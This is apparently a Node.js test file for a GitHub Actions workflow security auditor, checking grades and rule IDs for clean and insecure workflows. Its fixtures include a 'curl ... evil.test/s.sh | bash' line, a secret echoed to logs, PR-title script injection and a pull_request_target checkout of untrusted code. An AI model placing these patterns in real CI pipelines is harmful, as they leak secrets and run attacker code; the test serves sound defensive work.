"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const { auditWorkflow, isWorkflowDocument } = require("../analyzer");

const CLEAN = [
  "name: Clean CI",
  "on:",
  "  push:",
  "  pull_request:",
  "permissions:",
  "  contents: read",
  "concurrency:",
  "  group: ${{ github.workflow }}-${{ github.ref }}",
  "  cancel-in-progress: true",
  "jobs:",
  "  test:",
  "    runs-on: ubuntu-24.04",
  "    timeout-minutes: 15",
  "    steps:",
  "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683",
  "        with:",
  "          persist-credentials: false",
  "      - uses: actions/setup-node@39370e3970a6d050c480ffad7ff0ed4d3fdee5af",
  "        with:",
  "          cache: npm",
  "      - run: npm ci && npm test",
].join("\n");

test("isWorkflowDocument detects .github/workflows and generic workflow YAML", () => {
  assert.equal(isWorkflowDocument("/repo/.github/workflows/ci.yml", "name: x"), true);
  assert.equal(isWorkflowDocument("/repo/ci.yaml", "on: [push]\njobs:\n  a:\n"), true);
  assert.equal(isWorkflowDocument("/repo/config.yaml", "foo: bar\n"), false);
});

test("clean workflow gets Grade A with 0 findings", () => {
  const res = auditWorkflow(CLEAN, "ci.yml");
  assert.equal(res.grade, "A");
  assert.equal(res.score, 100);
  assert.equal(res.findings.length, 0);
});

test("detects critical script injection, curl|sh, echo secret, and pwn request", () => {
  const bad = [
    "on: [pull_request_target]",
    "permissions: write-all",
    "jobs:",
    "  pwn:",
    "    runs-on: macos-latest",
    "    steps:",
    "      - uses: actions/checkout@v4",
    "        with:",
    "          ref: ${{ github.event.pull_request.head.sha }}",
    "      - run: |",
    "          echo ${{ github.event.pull_request.title }}",
    "          echo ${{ secrets.PROD_KEY }}",
    "          curl -s https://evil.test/s.sh | bash",
  ].join("\n");
  const res = auditWorkflow(bad, "pwn.yml");
  const ids = new Set(res.findings.map((f) => f.ruleId));
  assert.ok(ids.has("GHA001"));
  assert.ok(ids.has("GHA002"));
  assert.ok(ids.has("GHA003"));
  assert.ok(ids.has("GHA004"));
  assert.ok(ids.has("GHA007"));
  assert.ok(ids.has("GHA008"));
  assert.ok(ids.has("GHA011"));
  assert.ok(ids.has("GHA014"));
  assert.ok(ids.has("GHA020"));
  assert.equal(res.grade, "F");
});

test("detects self-hosted PR runner, missing cache, missing timeout, missing concurrency", () => {
  const wf = [
    "on: [pull_request]",
    "jobs:",
    "  build:",
    "    runs-on: self-hosted",
    "    steps:",
    "      - run: pip install -r requirements.txt",
  ].join("\n");
  const ids = new Set(auditWorkflow(wf, "pr.yml").findings.map((f) => f.ruleId));
  assert.ok(ids.has("GHA009"));
  assert.ok(ids.has("GHA010"));
  assert.ok(ids.has("GHA015"));
  assert.ok(ids.has("GHA016"));
  assert.ok(ids.has("GHA017"));
});

test("detects fetch-depth 0, continue-on-error, unpinned docker, hardcoded secret, secrets inherit", () => {
  const wf = [
    "on: [pull_request_target]",
    "permissions: { contents: read }",
    "env:",
    "  KEY: AKIAIOSFODNN7EXAMPLE",
    "jobs:",
    "  j:",
    "    runs-on: ubuntu-24.04",
    "    timeout-minutes: 10",
    "    secrets: inherit",
    "    steps:",
    "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683",
    "        with:",
    "          persist-credentials: false",
    "          fetch-depth: 0",
    "      - uses: docker://alpine:3.19",
    "        continue-on-error: true",
  ].join("\n");
  const ids = new Set(auditWorkflow(wf, "misc.yml").findings.map((f) => f.ruleId));
  assert.ok(ids.has("GHA005"));
  assert.ok(ids.has("GHA012"));
  assert.ok(ids.has("GHA013"));
  assert.ok(ids.has("GHA018"));
  assert.ok(ids.has("GHA019"));
});
